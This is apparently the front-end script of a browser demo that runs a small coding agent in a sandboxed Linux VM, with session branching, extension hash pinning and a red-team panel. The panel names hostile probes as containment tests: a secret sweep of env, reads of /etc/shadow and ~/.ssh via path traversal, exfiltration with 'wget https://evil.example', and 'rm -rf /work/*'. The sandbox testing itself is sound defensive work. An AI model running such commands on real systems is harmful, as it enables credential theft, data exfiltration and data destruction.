import {
  SEEDED_PROJECT_FILES,
  PI_CORE_TOOLS,
  VERIFIED_EXTENSION_SOURCE,
  TAMPERED_EXTENSION_SOURCE,
  PINNED_EXTENSION_SHA256,
  COMPATIBILITY_MATRIX,
  SessionTree,
  verifyPinnedExtension,
  getScriptedPiAction,
  parseModelAction,
} from "/lib/pi-tools.js";
import { highlightElement } from "/lib/syntax-highlight.js";

const isEmbedMode = new URLSearchParams(window.location.search).get("embed") === "1";
if (isEmbedMode) {
  document.documentElement.dataset.embed = "1";
}

if (window.parent !== window || isEmbedMode) {
  let lastPostedHeight = 0;
  let heightRaf = 0;
  const postHeight = () => {
    heightRaf = 0;
    const height = Math.ceil(document.documentElement.scrollHeight);
    if (Math.abs(height - lastPostedHeight) >= 4) {
      lastPostedHeight = height;
      window.parent.postMessage({ type: "aifocus:lab-height", height }, "*");
    }
  };
  const scheduleHeightPost = () => {
    if (!heightRaf) {
      heightRaf = window.requestAnimationFrame(postHeight);
    }
  };
  if (typeof ResizeObserver === "function" && document.body) {
    const observer = new ResizeObserver(scheduleHeightPost);
    observer.observe(document.body);
  }
  window.addEventListener("load", scheduleHeightPost);
  scheduleHeightPost();
}

function setHighlightedCode(codeEl, text, lang = "auto") {
  if (!codeEl) return;
  highlightElement(codeEl, String(text ?? ""), lang);
}

function setPill(el, text, variant) {
  if (!el) return;
  el.textContent = text;
  el.className = `pill pill-${variant}`;
}

function shortHash(hex) {
  if (!hex || typeof hex !== "string") return "—";
  return hex.length > 20 ? `${hex.slice(0, 12)}…${hex.slice(-8)}` : hex;
}

function isNestedIframe() {
  try {
    return window.self !== window.top;
  } catch {
    return true;
  }
}

const state = {
  worker: null,
  rpcSeq: 0,
  pending: new Map(),
  vmBooted: false,
  busy: false,
  files: { ...SEEDED_PROJECT_FILES },
  selectedFile: "calc.awk",
  preTaskDigest: "",
  currentDigest: "",
  session: new SessionTree({
    workspaceSnapshot: { ...SEEDED_PROJECT_FILES },
  }),
  selectedNodeId: "",
  registeredExtension: null,
  portAuthorityAi: null,
  matrixFilter: "all",
  redteamResults: new Map(),
};

state.selectedNodeId = state.session.activeNodeId;

const dom = {
  vmStatusPill: document.getElementById("vm-status-pill"),
  backendStatusPill: document.getElementById("backend-status-pill"),
  bootVmBtn: document.getElementById("boot-vm-btn"),
  rebootVmBtn: document.getElementById("reboot-vm-btn"),
  metaKernel: document.getElementById("meta-kernel"),
  metaBootMs: document.getElementById("meta-boot-ms"),
  metaPretaskHash: document.getElementById("meta-pretask-hash"),
  connectPaBtn: document.getElementById("connect-pa-btn"),
  paIframeWarning: document.getElementById("pa-iframe-warning"),
  ollamaControls: document.getElementById("ollama-controls"),
  ollamaModel: document.getElementById("ollama-model"),
  ollamaUrl: document.getElementById("ollama-url"),
  backendDetailMsg: document.getElementById("backend-detail-msg"),
  testSuitePill: document.getElementById("test-suite-pill"),
  runPiLoopBtn: document.getElementById("run-pi-loop-btn"),
  stepPiTurnBtn: document.getElementById("step-pi-turn-btn"),
  resetSessionBtn: document.getElementById("reset-session-btn"),
  loopStatusMsg: document.getElementById("loop-status-msg"),
  currentHashBadge: document.getElementById("current-hash-badge"),
  workFileTabs: document.getElementById("work-file-tabs"),
  workFileViewer: document.getElementById("work-file-viewer"),
  manualToolForm: document.getElementById("manual-tool-form"),
  manualToolName: document.getElementById("manual-tool-name"),
  manualToolInput: document.getElementById("manual-tool-input"),
  manualExtraFields: document.getElementById("manual-extra-fields"),
  manualOldLabel: document.getElementById("manual-old-label"),
  manualOldText: document.getElementById("manual-old-text"),
  manualNewWrap: document.getElementById("manual-new-wrap"),
  manualNewText: document.getElementById("manual-new-text"),
  activeBranchBadge: document.getElementById("active-branch-badge"),
  sessionTreeList: document.getElementById("session-tree-list"),
  selectedNodeBadge: document.getElementById("selected-node-badge"),
  turnDetailCode: document.getElementById("turn-detail-code"),
  extStatusPill: document.getElementById("ext-status-pill"),
  verifyCleanExtBtn: document.getElementById("verify-clean-ext-btn"),
  verifyTamperedExtBtn: document.getElementById("verify-tampered-ext-btn"),
  runRegisteredExtBtn: document.getElementById("run-registered-ext-btn"),
  extVerifyOutput: document.getElementById("ext-verify-output"),
  extExecOutput: document.getElementById("ext-exec-output"),
  redteamStatusPill: document.getElementById("redteam-status-pill"),
  redteamAllBtn: document.getElementById("redteam-all-btn"),
  redteamEnvBtn: document.getElementById("redteam-env-btn"),
  redteamSshBtn: document.getElementById("redteam-ssh-btn"),
  redteamNetBtn: document.getElementById("redteam-net-btn"),
  redteamRmBtn: document.getElementById("redteam-rm-btn"),
  rollbackBtn: document.getElementById("rollback-btn"),
  proofBaselineHash: document.getElementById("proof-baseline-hash"),
  proofCurrentHash: document.getElementById("proof-current-hash"),
  proofMatchPill: document.getElementById("proof-match-pill"),
  redteamResults: document.getElementById("redteam-results"),
  compatTableBody: document.getElementById("compat-table-body"),
};

function ensureWorker() {
  if (state.worker) return state.worker;
  const worker = new Worker("/pi-vm-worker.js", { type: "module", name: "pi-vm-worker" });
  worker.addEventListener("message", (event) => {
    const msg = event.data;
    if (!msg || typeof msg !== "object" || typeof msg.id !== "number") return;
    const entry = state.pending.get(msg.id);
    if (!entry) return;
    state.pending.delete(msg.id);
    if (msg.ok) {
      entry.resolve(msg.result);
    } else {
      entry.reject(new Error(msg.error || "Worker request failed"));
    }
  });
  worker.addEventListener("error", (event) => {
    const err = new Error(event.message || "Dedicated Worker crashed");
    for (const entry of state.pending.values()) {
      entry.reject(err);
    }
    state.pending.clear();
    state.vmBooted = false;
    setPill(dom.vmStatusPill, "VM: Error", "danger");
  });
  state.worker = worker;
  return worker;
}

function callWorker(payload) {
  const worker = ensureWorker();
  const id = ++state.rpcSeq;
  return new Promise((resolve, reject) => {
    state.pending.set(id, { resolve, reject });
    worker.postMessage({ ...payload, id });
  });
}

function updateIntegrityDisplay() {
  if (dom.metaPretaskHash) {
    dom.metaPretaskHash.textContent = state.preTaskDigest || "—";
  }
  if (dom.proofBaselineHash) {
    dom.proofBaselineHash.textContent = state.preTaskDigest || "—";
  }
  if (dom.proofCurrentHash) {
    dom.proofCurrentHash.textContent = state.currentDigest || "—";
  }
  if (dom.currentHashBadge) {
    dom.currentHashBadge.textContent = `SHA-256: ${shortHash(state.currentDigest)}`;
  }
  if (!state.preTaskDigest) {
    setPill(dom.proofMatchPill, "Awaiting boot", "warn");
  } else if (state.currentDigest === state.preTaskDigest) {
    setPill(dom.proofMatchPill, "Exact Pre-Task Match", "ok");
  } else if (Object.keys(state.files).length === 0) {
    setPill(dom.proofMatchPill, "Wiped (0 files) — Rollback Ready", "danger");
  } else {
    setPill(dom.proofMatchPill, "Modified Workspace", "info");
  }
}

function renderWorkspaceFiles() {
  const names = Object.keys(state.files).sort();
  if (!dom.workFileTabs) return;
  dom.workFileTabs.textContent = "";

  if (names.length === 0) {
    const emptyBadge = document.createElement("span");
    emptyBadge.className = "mono-badge";
    emptyBadge.textContent = "(empty /work directory — click 1-Click Pre-Task Rollback)";
    dom.workFileTabs.appendChild(emptyBadge);
    setHighlightedCode(dom.workFileViewer, "# /work is currently empty.\n# Run 1-Click Pre-Task Rollback to restore the seeded workspace.", "auto");
    updateIntegrityDisplay();
    return;
  }

  if (!Object.prototype.hasOwnProperty.call(state.files, state.selectedFile)) {
    state.selectedFile = names[0];
  }

  for (const name of names) {
    const btn = document.createElement("button");
    btn.type = "button";
    btn.className = `file-tab${name === state.selectedFile ? " is-active" : ""}`;
    btn.setAttribute("role", "tab");
    btn.setAttribute("aria-selected", String(name === state.selectedFile));
    btn.textContent = `/work/${name}`;
    btn.addEventListener("click", () => {
      state.selectedFile = name;
      renderWorkspaceFiles();
    });
    dom.workFileTabs.appendChild(btn);
  }

  const content = state.files[state.selectedFile] ?? "";
  setHighlightedCode(dom.workFileViewer, content, "auto");
  updateIntegrityDisplay();
}

function renderSelectedTurnDetail() {
  const node = state.session.getNode(state.selectedNodeId);
  if (!node) {
    if (dom.selectedNodeBadge) dom.selectedNodeBadge.textContent = "node: —";
    return;
  }
  if (dom.selectedNodeBadge) {
    dom.selectedNodeBadge.textContent = `${node.id} · ${node.branch} · ${node.kind}`;
  }
  const detailLines = [
    `node: ${node.id} (parent: ${node.parentId ?? "none"})`,
    `branch: ${node.branch}`,
    `kind: ${node.kind}`,
    `label: ${node.label}`,
    `summary: ${node.summary}`,
    `workspace_sha256: ${node.workspaceSha256 ?? "—"}`,
    `timestamp: ${node.createdAt}`,
  ];
  if (node.payload && Object.keys(node.payload).length > 0) {
    detailLines.push("", "--- payload ---", JSON.stringify(node.payload, null, 2));
  }
  setHighlightedCode(dom.turnDetailCode, detailLines.join("\n"), "auto");
}

function renderSessionTree() {
  if (!dom.sessionTreeList) return;
  dom.sessionTreeList.textContent = "";
  if (dom.activeBranchBadge) {
    dom.activeBranchBadge.textContent = `branch: ${state.session.activeBranch} (head: ${state.session.activeNodeId})`;
  }

  const activeSet = new Set(state.session.getActivePath().map((n) => n.id));
  const nodes = state.session.getAllNodes();

  for (const node of nodes) {
    const row = document.createElement("div");
    row.className = "tree-node";
    if (activeSet.has(node.id)) row.classList.add("is-active");
    if (node.id === state.selectedNodeId) row.classList.add("is-selected");

    const main = document.createElement("div");
    main.className = "tree-node-main";

    const idSpan = document.createElement("span");
    idSpan.className = "tree-node-id";
    idSpan.textContent = node.id;

    const branchSpan = document.createElement("span");
    branchSpan.className = "tree-branch-tag";
    branchSpan.textContent = node.branch;

    const labelSpan = document.createElement("span");
    labelSpan.className = "tree-node-label";
    labelSpan.textContent = node.label;

    const summarySpan = document.createElement("span");
    summarySpan.className = "tree-node-summary";
    summarySpan.textContent = node.summary;

    main.append(idSpan, branchSpan, labelSpan, summarySpan);

    const actions = document.createElement("div");
    actions.className = "tree-node-actions";

    const inspectBtn = document.createElement("button");
    inspectBtn.type = "button";
    inspectBtn.className = "mini-btn";
    inspectBtn.textContent = "Inspect";
    inspectBtn.addEventListener("click", () => {
      state.selectedNodeId = node.id;
      renderSessionTree();
      renderSelectedTurnDetail();
    });

    const branchBtn = document.createElement("button");
    branchBtn.type = "button";
    branchBtn.className = "mini-btn";
    branchBtn.textContent = "Rewind & Branch";
    branchBtn.addEventListener("click", () => {
      void rewindAndBranch(node.id);
    });

    actions.append(inspectBtn, branchBtn);
    row.append(main, actions);
    dom.sessionTreeList.appendChild(row);
  }

  renderSelectedTurnDetail();
}

async function ensureBooted(fresh = false) {
  if (state.vmBooted && !fresh) return;
  setPill(dom.vmStatusPill, fresh ? "VM: Rebooting…" : "VM: Booting Linux 7.x…", "warn");
  const res = await callWorker({ type: "boot", fresh });
  state.vmBooted = true;
  state.files = { ...res.files };
  state.preTaskDigest = res.preTaskDigest;
  state.currentDigest = res.digest.sha256;

  if (dom.metaKernel) dom.metaKernel.textContent = res.kernelRelease;
  if (dom.metaBootMs) dom.metaBootMs.textContent = `${res.bootDurationMs} ms`;
  setPill(dom.vmStatusPill, `VM: Linux 7.x Ready (${res.bootDurationMs} ms)`, "ok");

  const rootNode = state.session.getNode("n1");
  if (rootNode && !rootNode.workspaceSha256) {
    rootNode.workspaceSha256 = res.preTaskDigest;
    rootNode.workspaceSnapshot = { ...res.files };
  }

  renderWorkspaceFiles();
  renderSessionTree();
}

async function rewindAndBranch(nodeId) {
  if (state.busy) return;
  const target = state.session.getNode(nodeId);
  if (!target) return;
  state.busy = true;
  try {
    await ensureBooted(false);
    const branchRes = state.session.branchFrom(nodeId);
    if (!branchRes.ok) {
      if (dom.loopStatusMsg) dom.loopStatusMsg.textContent = branchRes.error;
      return;
    }
    if (target.workspaceSnapshot) {
      const restored = await callWorker({
        type: "rollback",
        snapshot: target.workspaceSnapshot,
        expectedSha256: target.workspaceSha256 || undefined,
      });
      state.files = { ...restored.files };
      state.currentDigest = restored.digest.sha256;
    }
    state.selectedNodeId = nodeId;
    if (dom.loopStatusMsg) {
      dom.loopStatusMsg.textContent = `Rewound to ${nodeId} and opened ${branchRes.branch} with matching /work snapshot (${shortHash(state.currentDigest)}).`;
    }
    renderWorkspaceFiles();
    renderSessionTree();
  } catch (err) {
    if (dom.loopStatusMsg) {
      dom.loopStatusMsg.textContent = `Rewind failed: ${err instanceof Error ? err.message : String(err)}`;
    }
  } finally {
    state.busy = false;
  }
}

function getSelectedBackendId() {
  const checked = document.querySelector('input[name="model-backend"]:checked');
  return checked ? checked.value : "scripted";
}

function updateBackendControls() {
  const id = getSelectedBackendId();
  if (dom.connectPaBtn) dom.connectPaBtn.hidden = id !== "port-authority";
  if (dom.ollamaControls) dom.ollamaControls.hidden = id !== "ollama";
  if (dom.paIframeWarning) {
    dom.paIframeWarning.hidden = !(id === "port-authority" && isNestedIframe());
  }

  if (id === "scripted") {
    setPill(dom.backendStatusPill, "Backend: Scripted Pi Loop", "info");
    if (dom.backendDetailMsg) {
      dom.backendDetailMsg.textContent =
        "Ready: deterministic 4-tool loop runs immediately with zero external keys.";
    }
  } else if (id === "port-authority") {
    const ready = Boolean(state.portAuthorityAi?.ready);
    const label = state.portAuthorityAi?.model?.name || state.portAuthorityAi?.model?.id || "Not Connected";
    setPill(dom.backendStatusPill, ready ? `Backend: PA (${label})` : "Backend: PA (Disconnected)", ready ? "ok" : "warn");
    if (dom.backendDetailMsg) {
      dom.backendDetailMsg.textContent = ready
        ? `Connected to Port Authority (${label}) in host tab. Guest VM still receives zero API keys.`
        : "Click Connect Port Authority to pick a model over llmchannel.dev.";
    }
  } else if (id === "chrome-ai") {
    const available = Boolean(globalThis.LanguageModel && typeof globalThis.LanguageModel.create === "function");
    setPill(dom.backendStatusPill, available ? "Backend: Chrome AI Ready" : "Backend: Chrome AI Unavailable", available ? "ok" : "warn");
    if (dom.backendDetailMsg) {
      dom.backendDetailMsg.textContent = available
        ? "Chrome Built-in LanguageModel detected in host tab."
        : "globalThis.LanguageModel is not exposed in this browser; switch to Scripted Pi Loop or Ollama.";
    }
  } else if (id === "ollama") {
    const model = (dom.ollamaModel?.value || "qwen2.5:7b").trim();
    setPill(dom.backendStatusPill, `Backend: Ollama (${model})`, "info");
    if (dom.backendDetailMsg) {
      dom.backendDetailMsg.textContent = `Host tab will call ${dom.ollamaUrl?.value || "http://localhost:11434/v1/chat/completions"} (guest VM stays offline).`;
    }
  }
}

async function connectPortAuthority() {
  if (isNestedIframe()) {
    if (dom.paIframeWarning) dom.paIframeWarning.hidden = false;
    setPill(dom.backendStatusPill, "Backend: PA Refused in Iframe", "warn");
    return;
  }
  try {
    setPill(dom.backendStatusPill, "Backend: Connecting PA…", "warn");
    const routerUrl = "https://llmchannel.dev/router.js";
    const mod = await import(routerUrl);
    if (!state.portAuthorityAi) {
      state.portAuthorityAi = await mod.connect();
    }
    await state.portAuthorityAi.choose();
    updateBackendControls();
  } catch (err) {
    setPill(dom.backendStatusPill, "Backend: PA Error", "danger");
    if (dom.backendDetailMsg) {
      dom.backendDetailMsg.textContent = `Port Authority error: ${err instanceof Error ? err.message : String(err)}`;
    }
  }
}

function buildLlmMessagesFromActivePath() {
  const path = state.session.getActivePath();
  const messages = [
    {
      role: "system",
      content: [
        "You are a minimalist Pi coding agent with 4 tools: read, write, edit, bash.",
        "Task: Inspect /work/calc.awk, run `sh /work/run-tests.sh` via bash, fix the bulk discount boundary bug (`qty > 5` -> `qty >= 5`) using surgical `edit`, and re-run `sh /work/run-tests.sh` to confirm exit code 0.",
        'If native tool calls are unavailable, respond with ONLY a JSON object: {"tool":"read"|"write"|"edit"|"bash","args":{...}} or {"done":true,"summary":"..."}.',
      ].join("\n"),
    },
    {
      role: "user",
      content: "Fix the failing test in /work and confirm `sh /work/run-tests.sh` passes.",
    },
  ];

  for (const node of path) {
    if (node.kind === "tool_result") {
      messages.push({
        role: "user",
        content: `Tool result (${node.label}):\n${JSON.stringify(node.payload)}`,
      });
    }
  }
  return messages;
}

async function requestNextActionFromBackend() {
  const backendId = getSelectedBackendId();
  const activePath = state.session.getActivePath();

  if (backendId === "scripted") {
    return getScriptedPiAction(activePath);
  }

  const messages = buildLlmMessagesFromActivePath();

  if (backendId === "port-authority") {
    if (!state.portAuthorityAi || !state.portAuthorityAi.ready) {
      throw new Error('Port Authority is not connected. Click "Connect Port Authority" first.');
    }
    const res = await state.portAuthorityAi.chat.completions.create({
      messages,
      tools: PI_CORE_TOOLS,
      tool_choice: "auto",
      temperature: 0,
      max_tokens: 600,
    });
    const choice = res?.choices?.[0]?.message ?? {};
    const toolCalls = Array.isArray(choice.tool_calls)
      ? choice.tool_calls.map((tc) => ({
          name: tc?.function?.name,
          argumentsRaw:
            typeof tc?.function?.arguments === "string"
              ? tc.function.arguments
              : JSON.stringify(tc?.function?.arguments ?? {}),
        }))
      : [];
    return parseModelAction({ content: choice.content || "", toolCalls });
  }

  if (backendId === "chrome-ai") {
    const lm = globalThis.LanguageModel;
    if (!lm || typeof lm.create !== "function") {
      throw new Error("Chrome Built-in LanguageModel is not available in this browser.");
    }
    const systemPrompt = messages[0].content;
    const convo = messages
      .slice(1)
      .map((m) => `${m.role.toUpperCase()}: ${m.content}`)
      .join("\n\n");
    const session = await lm.create({
      initialPrompts: [{ role: "system", content: systemPrompt }],
    });
    try {
      const text = await session.prompt(convo);
      return parseModelAction({ content: String(text ?? "") });
    } finally {
      if (typeof session.destroy === "function") session.destroy();
    }
  }

  const model = (dom.ollamaModel?.value || "qwen2.5:7b").trim();
  const endpoint = (dom.ollamaUrl?.value || "http://localhost:11434/v1/chat/completions").trim();
  const res = await fetch(endpoint, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      model,
      messages,
      tools: PI_CORE_TOOLS,
      tool_choice: "auto",
      temperature: 0,
      stream: false,
    }),
  });
  const text = await res.text();
  if (!res.ok) {
    throw new Error(`Ollama HTTP ${res.status}: ${text.slice(0, 200)}`);
  }
  const data = JSON.parse(text);
  const choice = data?.choices?.[0]?.message ?? {};
  const toolCalls = Array.isArray(choice.tool_calls)
    ? choice.tool_calls.map((tc) => ({
        name: tc?.function?.name,
        argumentsRaw:
          typeof tc?.function?.arguments === "string"
            ? tc.function.arguments
            : JSON.stringify(tc?.function?.arguments ?? {}),
      }))
    : [];
  return parseModelAction({ content: choice.content || "", toolCalls });
}

async function executeAndRecordTool(tool, args) {
  await ensureBooted(false);
  const callSummary =
    tool === "bash"
      ? String(args.command || "")
      : String(args.path || "");

  const res = await callWorker({ type: "tool", tool, args });
  if (res.files) {
    state.files = { ...res.files };
  }
  if (res.digest?.sha256) {
    state.currentDigest = res.digest.sha256;
  }

  let summary = "";
  if (tool === "read") {
    summary = res.ok
      ? `Read ${res.path} (${res.bytes} bytes, ${res.durationMs} ms)`
      : `Blocked/Failed: ${res.error}`;
  } else if (tool === "write") {
    summary = res.ok
      ? `Wrote ${res.path} (${res.bytes} bytes, ${res.durationMs} ms)`
      : `Blocked/Failed: ${res.error}`;
  } else if (tool === "edit") {
    summary = res.ok
      ? `Patched ${res.path} L${res.lineStart} (${res.durationMs} ms)`
      : `Edit failed: ${res.error}`;
  } else if (tool === "bash") {
    summary = `exit=${res.exitCode} (${res.durationMs} ms) — ${callSummary}`;
    if (callSummary.includes("run-tests.sh")) {
      setPill(
        dom.testSuitePill,
        res.exitCode === 0 ? "Tests: PASS (exit 0)" : `Tests: FAIL (exit ${res.exitCode})`,
        res.exitCode === 0 ? "ok" : "danger"
      );
    }
  }

  const node = state.session.append({
    kind: "tool_result",
    label: `${tool}(${callSummary})`,
    summary,
    payload: {
      tool,
      ...args,
      ok: res.ok,
      exitCode: res.exitCode ?? null,
      stdout: res.stdout ?? undefined,
      stderr: res.stderr ?? undefined,
      diff: res.diff ?? undefined,
      contentPreview:
        typeof res.content === "string" ? res.content.slice(0, 600) : undefined,
      error: res.error ?? undefined,
      durationMs: res.durationMs,
    },
    workspaceSha256: state.currentDigest,
    workspaceSnapshot: { ...state.files },
  });

  state.selectedNodeId = node.id;
  if (res.relPath && Object.prototype.hasOwnProperty.call(state.files, res.relPath)) {
    state.selectedFile = res.relPath;
  }
  renderWorkspaceFiles();
  renderSessionTree();
  return res;
}

async function stepPiTurn() {
  const action = await requestNextActionFromBackend();
  if (action.parseError) {
    const errNode = state.session.append({
      kind: "assistant",
      label: "parse_error",
      summary: action.parseError,
      payload: { error: action.parseError },
      workspaceSha256: state.currentDigest,
      workspaceSnapshot: { ...state.files },
    });
    state.selectedNodeId = errNode.id;
    renderSessionTree();
    return { done: true, message: action.parseError };
  }

  if (action.done) {
    const doneNode = state.session.append({
      kind: "assistant",
      label: "assistant:done",
      summary: action.finalMessage || "Completed.",
      payload: { message: action.finalMessage || "Completed." },
      workspaceSha256: state.currentDigest,
      workspaceSnapshot: { ...state.files },
    });
    state.selectedNodeId = doneNode.id;
    renderSessionTree();
    return { done: true, message: action.finalMessage || "Completed." };
  }

  await executeAndRecordTool(action.tool, action.args || {});
  return { done: false, message: action.rationale || `Executed ${action.tool}` };
}

async function runFullPiLoop() {
  if (state.busy) return;
  state.busy = true;
  try {
    await ensureBooted(false);
    if (dom.loopStatusMsg) dom.loopStatusMsg.textContent = "Running 4-tool Pi loop inside Linux 7.x…";
    for (let step = 0; step < 6; step += 1) {
      const outcome = await stepPiTurn();
      if (dom.loopStatusMsg) dom.loopStatusMsg.textContent = outcome.message;
      if (outcome.done) break;
    }
  } catch (err) {
    if (dom.loopStatusMsg) {
      dom.loopStatusMsg.textContent = `Loop error: ${err instanceof Error ? err.message : String(err)}`;
    }
  } finally {
    state.busy = false;
  }
}

async function runSinglePiStep() {
  if (state.busy) return;
  state.busy = true;
  try {
    await ensureBooted(false);
    const outcome = await stepPiTurn();
    if (dom.loopStatusMsg) dom.loopStatusMsg.textContent = outcome.message;
  } catch (err) {
    if (dom.loopStatusMsg) {
      dom.loopStatusMsg.textContent = `Step error: ${err instanceof Error ? err.message : String(err)}`;
    }
  } finally {
    state.busy = false;
  }
}

async function resetSessionAndWorkspace() {
  if (state.busy) return;
  state.busy = true;
  try {
    await ensureBooted(false);
    const restored = await callWorker({ type: "rollback" });
    state.files = { ...restored.files };
    state.currentDigest = restored.digest.sha256;
    state.session = new SessionTree({
      workspaceSha256: state.preTaskDigest,
      workspaceSnapshot: { ...restored.files },
    });
    state.selectedNodeId = state.session.activeNodeId;
    setPill(dom.testSuitePill, "Tests: Reset (Bug Present)", "warn");
    if (dom.loopStatusMsg) {
      dom.loopStatusMsg.textContent = "Session tree cleared and /work restored to initial buggy baseline.";
    }
    renderWorkspaceFiles();
    renderSessionTree();
  } catch (err) {
    if (dom.loopStatusMsg) {
      dom.loopStatusMsg.textContent = `Reset error: ${err instanceof Error ? err.message : String(err)}`;
    }
  } finally {
    state.busy = false;
  }
}

async function handleVerifyExtension(tampered) {
  const source = tampered ? TAMPERED_EXTENSION_SOURCE : VERIFIED_EXTENSION_SOURCE;
  const check = await verifyPinnedExtension({
    name: "csv_audit",
    source,
    expectedSha256: PINNED_EXTENSION_SHA256,
    referenceSource: VERIFIED_EXTENSION_SOURCE,
  });

  if (check.ok) {
    state.registeredExtension = {
      name: "csv_audit",
      sha256: check.actualSha256,
      command:
        "awk -F, 'NR>1 { elig=($4==\"bulk\" && $2+0>=5)?\"YES\":\"NO\"; printf \"%s qty=%d unit=%d tier=%s bulk_discount=%s\\n\", $1, $2, $3, $4, elig }' /work/data.csv",
    };
    setPill(dom.extStatusPill, "Extension: Verified & Registered", "ok");
    if (dom.runRegisteredExtBtn) dom.runRegisteredExtBtn.disabled = false;
  } else {
    state.registeredExtension = null;
    setPill(dom.extStatusPill, "Extension: Tamper Rejected", "danger");
    if (dom.runRegisteredExtBtn) dom.runRegisteredExtBtn.disabled = true;
  }

  const lines = [
    `extension: ${check.name}`,
    `verdict: ${check.verdict}`,
    `byte_length: ${check.byteLength}`,
    `expected_sha256: ${check.expectedSha256}`,
    `actual_sha256:   ${check.actualSha256}`,
    `detail: ${check.diffDetail}`,
  ];
  setHighlightedCode(dom.extVerifyOutput, lines.join("\n"), "auto");
}

async function handleRunRegisteredExtension() {
  if (!state.registeredExtension || state.busy) return;
  state.busy = true;
  try {
    await ensureBooted(false);
    const res = await callWorker({
      type: "tool",
      tool: "bash",
      args: { command: state.registeredExtension.command },
    });
    const out = [
      `# Tool: csv_audit (pinned sha256=${shortHash(state.registeredExtension.sha256)})`,
      `# Exit: ${res.exitCode} (${res.durationMs} ms)`,
      "",
      res.stdout || res.stderr || "(no output)",
    ].join("\n");
    setHighlightedCode(dom.extExecOutput, out, "auto");
  } catch (err) {
    setHighlightedCode(
      dom.extExecOutput,
      `Extension execution failed: ${err instanceof Error ? err.message : String(err)}`,
      "auto"
    );
  } finally {
    state.busy = false;
  }
}

function renderRedTeamCards() {
  if (!dom.redteamResults) return;
  const order = ["env-sweep", "ssh-shadow-traversal", "network-exfil", "rm-wipe"];
  const defaults = {
    "env-sweep": {
      title: "(a) Guest env Secret Sweep",
      verdict: "Not run yet.",
      stdout: "Runs `env` inside Linux 7.x and scans for API keys, tokens, or credentials.",
    },
    "ssh-shadow-traversal": {
      title: "(b) ~/.ssh, /etc/shadow & Path Traversal Probe",
      verdict: "Not run yet.",
      stdout: "Tests path guard on `/work/../../etc/shadow` plus guest `/root/.ssh` and `/etc/shadow`.",
    },
    "network-exfil": {
      title: "(c) Outbound Exfiltration (`wget https://evil.example`)",
      verdict: "Not run yet.",
      stdout: "Attempts HTTPS exfiltration with guest `net: undefined`.",
    },
    "rm-wipe": {
      title: "(d) Destructive Workspace Wipe (`rm -rf /work/*`)",
      verdict: "Not run yet.",
      stdout: "Wipes `/work` inside guest 9p MemoryFs so you can verify 1-Click Pre-Task Rollback.",
    },
  };

  dom.redteamResults.textContent = "";
  for (const id of order) {
    const res = state.redteamResults.get(id);
    const card = document.createElement("article");
    card.className = "attack-card";
    if (res) {
      card.classList.add(id === "rm-wipe" ? "is-alert" : res.contained ? "is-contained" : "is-alert");
    }

    const h3 = document.createElement("h3");
    h3.textContent = res ? res.title : defaults[id].title;

    const verdict = document.createElement("p");
    verdict.className = "attack-verdict";
    verdict.textContent = res
      ? `${res.verdict} (exit=${res.exitCode}, ${res.durationMs} ms)`
      : defaults[id].verdict;

    const pre = document.createElement("pre");
    pre.className = "code-view compact-pre";
    pre.tabIndex = 0;
    const code = document.createElement("code");
    const bodyText = res
      ? `$ ${res.command}\n\n${res.stdout || "(empty output)"}`
      : defaults[id].stdout;
    setHighlightedCode(code, bodyText, "auto");
    pre.appendChild(code);

    card.append(h3, verdict, pre);
    dom.redteamResults.appendChild(card);
  }
}

async function runRedTeam(attack) {
  if (state.busy) return;
  state.busy = true;
  try {
    await ensureBooted(false);
    setPill(dom.redteamStatusPill, "Red-Team: Executing…", "warn");
    const res = await callWorker({ type: "redteam", attack });
    for (const item of res.results) {
      state.redteamResults.set(item.id, item);
    }
    state.files = { ...res.files };
    state.currentDigest = res.digest.sha256;
    const allContained = Array.from(state.redteamResults.values()).every((r) => r.contained);
    setPill(
      dom.redteamStatusPill,
      allContained ? "Red-Team: Contained in Guest VM" : "Red-Team: Check Output",
      allContained ? "ok" : "danger"
    );
    renderRedTeamCards();
    renderWorkspaceFiles();
  } catch (err) {
    setPill(dom.redteamStatusPill, "Red-Team: Error", "danger");
    if (dom.loopStatusMsg) {
      dom.loopStatusMsg.textContent = `Red-team error: ${err instanceof Error ? err.message : String(err)}`;
    }
  } finally {
    state.busy = false;
  }
}

async function runPreTaskRollback() {
  if (state.busy) return;
  state.busy = true;
  try {
    await ensureBooted(false);
    const res = await callWorker({ type: "rollback" });
    state.files = { ...res.files };
    state.currentDigest = res.digest.sha256;

    const node = state.session.append({
      kind: "checkpoint",
      label: "rollback:pre-task",
      summary: res.exactMatch
        ? `Restored ${res.digest.fileCount} files byte-for-byte (SHA-256 verified)`
        : "Restored /work snapshot",
      payload: {
        exactMatch: res.exactMatch,
        restoredSha256: res.digest.sha256,
        preTaskDigest: res.preTaskDigest,
        guestSha256sum: res.guestSha256,
      },
      workspaceSha256: res.digest.sha256,
      workspaceSnapshot: { ...res.files },
    });
    state.selectedNodeId = node.id;
    setPill(
      dom.redteamStatusPill,
      res.exactMatch ? "Rollback: Byte-for-Byte Verified" : "Rollback: Completed",
      res.exactMatch ? "ok" : "warn"
    );
    renderWorkspaceFiles();
    renderSessionTree();
  } catch (err) {
    setPill(dom.redteamStatusPill, "Rollback: Error", "danger");
    if (dom.loopStatusMsg) {
      dom.loopStatusMsg.textContent = `Rollback error: ${err instanceof Error ? err.message : String(err)}`;
    }
  } finally {
    state.busy = false;
  }
}

function renderCompatibilityMatrix() {
  if (!dom.compatTableBody) return;
  dom.compatTableBody.textContent = "";
  const rows = COMPATIBILITY_MATRIX.filter((row) =>
    state.matrixFilter === "all" ? true : row.status === state.matrixFilter
  );

  for (const row of rows) {
    const tr = document.createElement("tr");

    const tdCap = document.createElement("td");
    const strong = document.createElement("strong");
    strong.textContent = row.capability;
    tdCap.appendChild(strong);

    const tdStatus = document.createElement("td");
    const badge = document.createElement("span");
    badge.className = row.status === "ready" ? "pill pill-ok" : "pill pill-warn";
    badge.textContent = row.status === "ready" ? "Runs Today" : "Needs Distro / Proxy";
    tdStatus.appendChild(badge);

    const tdBrowser = document.createElement("td");
    tdBrowser.textContent = row.browserVm;

    const tdNative = document.createElement("td");
    tdNative.textContent = row.nativePiCli;

    const tdReq = document.createElement("td");
    tdReq.textContent = row.requirement;

    tr.append(tdCap, tdStatus, tdBrowser, tdNative, tdReq);
    dom.compatTableBody.appendChild(tr);
  }
}

function updateManualToolFields() {
  const tool = dom.manualToolName?.value || "bash";
  if (!dom.manualExtraFields || !dom.manualToolInput || !dom.manualOldLabel || !dom.manualNewWrap) {
    return;
  }
  if (tool === "bash") {
    dom.manualExtraFields.hidden = true;
